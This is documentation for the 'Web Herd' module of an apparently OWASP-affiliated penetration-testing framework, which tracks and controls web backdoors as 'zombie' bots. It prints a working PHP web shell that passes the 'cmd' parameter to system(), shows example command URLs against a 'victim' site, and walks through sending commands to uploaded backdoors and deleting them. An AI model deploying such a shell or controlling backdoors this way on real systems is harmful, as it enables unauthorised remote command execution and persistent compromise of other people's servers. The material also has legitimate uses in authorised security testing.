#Web Herd (HTTP Bot) Module
This module is meant to make it less painful maintaining web backdoors over HTTP. the backdoors do not necessarily have to be from the Mth3lm3n3t [Shell Generator Module](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/wiki/Shell-Generator-Module). All they have to do is conform to the format of :

```php 
http://url-of-victim/path/to/backdoor.extension?commandParameter=Command
```

Using the example from the [Shell Generator Module](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/wiki/Shell-Generator-Module) it would be something like : 

```php 
http://victim.site/webdav/shell.php?cmd=whoami
```

This will help one consolidate all web backdoors in one location and prevent forgetting backdoors on target systems when done and saves the hustle of remembering where they are. No More runaway [web shells](http://www.cs.ucsb.edu/~cappello/172/project/WebShell11.html).

Each bot is configured with three inputs: 

* Zombie Name - Nice descriptive name for your bot
* Zombie Location - http path to the backdoor script 
* Zombie Parameter - parameter in the URL that receives commands e.g. cmd or someparameter etc

For purposes of this illustration we will set out our bot like this: 

* Attack Domain - attacker.google.com
* Victim Domain - demo.owasp-mth3l3m3nt-framework.com

Our backdoor has been uploaded through a [Webdav Exploit]() and the backdoor is as below: 

```php 
<?php 
if (isset($_REQUEST['cmd'])){ 
    $cmd=($_REQUEST["cmd"]); 
    echo system($cmd); 
    die; 
} 
?>
```
the address to the backdoor is http://demo.owasp-mth3l3m3nt-framework.com/webdav/cmd.php

## Adding a Bot to the Herd
* Click on **Web herd**
* Click on **New Zombie**
* Fill in the details as shown below: 

![Add Bot](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/blob/master/documentation/images/webot/add-bot.png)

In this case: 
* Zombie Name- Owned Framework
* Zombie Location - http://demo.owasp-mth3l3m3nt-framework.com/webdav/cmd.php
* Zombie Parameter - cmd (refer to backdoor code above to see this) 

Once a bot is added it will appear in the list as below: 

![Bot List](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/blob/master/documentation/images/webot/webot-list.png)

## Controlling Bots

To use a bot click on the control button next to it a new window will appear. 
* Type your command in the text box 
* Click on Command me 

A result will appear an example is shown below: 

![Bot Control](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/blob/master/documentation/images/webot/bot-control.png)

You can add as many bots as you please. Once all is done you need to destroy your bot then remove it from your inventory. 

## Deleting a Bot
* In the bot list **Control** On the bot you want to delete
* In the dialog type the delete command e.g. 

```php
windows: del /q script_name
linux: rm -f script_name
 ```

Our Current host is windows therefore deleting it will be as below: 
![Bot Delete](https://github.com/alienwithin/OWASP-mth3l3m3nt-framework/blob/master/documentation/images/webot/delete-bot.png)

* After doing this go back to the bot list by clicking **List all**
* Click on the **Delete** Button next to the bot.

You have now successfully removed your backdoor. 